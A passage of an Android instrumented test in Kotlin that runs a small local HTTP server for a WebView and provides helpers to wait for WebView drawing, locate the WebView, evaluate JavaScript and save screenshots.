                    var header = reader.readLine()
                    while (!header.isNullOrEmpty()) header = reader.readLine()
                    val path = android.net.Uri.parse(request.split(' ')[1]).path.orEmpty()
                    val resource = response(path)
                    val body = resource?.second ?: ByteArray(0)
                    val status = if (resource == null) "404 Not Found" else "200 OK"
                    val head = "HTTP/1.1 $status\r\nContent-Type: ${resource?.first ?: "text/plain"}\r\nContent-Length: ${body.size}\r\nConnection: close\r\n\r\n"
                    client.getOutputStream().apply { write(head.toByteArray()); write(body); flush() }
                }
            } catch (_: SocketException) {
            }
        }.apply { isDaemon = true; start() }

        override fun close() {
            socket.close()
            thread.join(1000)
        }
    }

    @Composable
    private fun SandboxHost(content: @Composable () -> Unit) {
        CloverTheme {
            Surface(Modifier.fillMaxSize()) {
                Column(Modifier.fillMaxSize().safeDrawingPadding().padding(12.dp)) {
                    content()
                }
            }
        }
    }

    private fun waitForWebDraw() {
        compose.waitForIdle()
        val view = webView() ?: error("Missing WebView")
        val latch = CountDownLatch(1)
        InstrumentationRegistry.getInstrumentation().runOnMainSync {
            view.postVisualStateCallback(1L, object : WebView.VisualStateCallback() {
                override fun onComplete(requestId: Long) {
                    view.postOnAnimation { latch.countDown() }
                }
            })
        }
        assertTrue(latch.await(5, TimeUnit.SECONDS))
        InstrumentationRegistry.getInstrumentation().waitForIdleSync()
    }

    private fun webView(): WebView? {
        var found: WebView? = null
        InstrumentationRegistry.getInstrumentation().runOnMainSync {
            fun visit(view: View): WebView? = if (view is WebView) view else if (view is ViewGroup) {
                (0 until view.childCount).firstNotNullOfOrNull { visit(view.getChildAt(it)) }
            } else null
            found = WindowInspector.getGlobalWindowViews().firstNotNullOfOrNull { visit(it) }
        }
        return found
    }

    private fun javascript(script: String): String? {
        val latch = CountDownLatch(1)
        var result: String? = null
        val view = webView()
        InstrumentationRegistry.getInstrumentation().runOnMainSync {
            view?.evaluateJavascript(script) {
                result = it
                latch.countDown()
            } ?: latch.countDown()
        }
        assertTrue("WebView callback timeout", latch.await(5, TimeUnit.SECONDS))
        return result
    }

    private fun screenshot(name: String) {
        val instrumentation = InstrumentationRegistry.getInstrumentation()
        val directory = InstrumentationRegistry.getArguments().getString("additionalTestOutputDir")
            ?.let(::File) ?: instrumentation.targetContext.getExternalFilesDir(null)!!
        directory.mkdirs()
        val target = File(directory, "$name.png")
        target.outputStream().use {
            instrumentation.uiAutomation.takeScreenshot().compress(Bitmap.CompressFormat.PNG, 100, it)
        }
    }
}
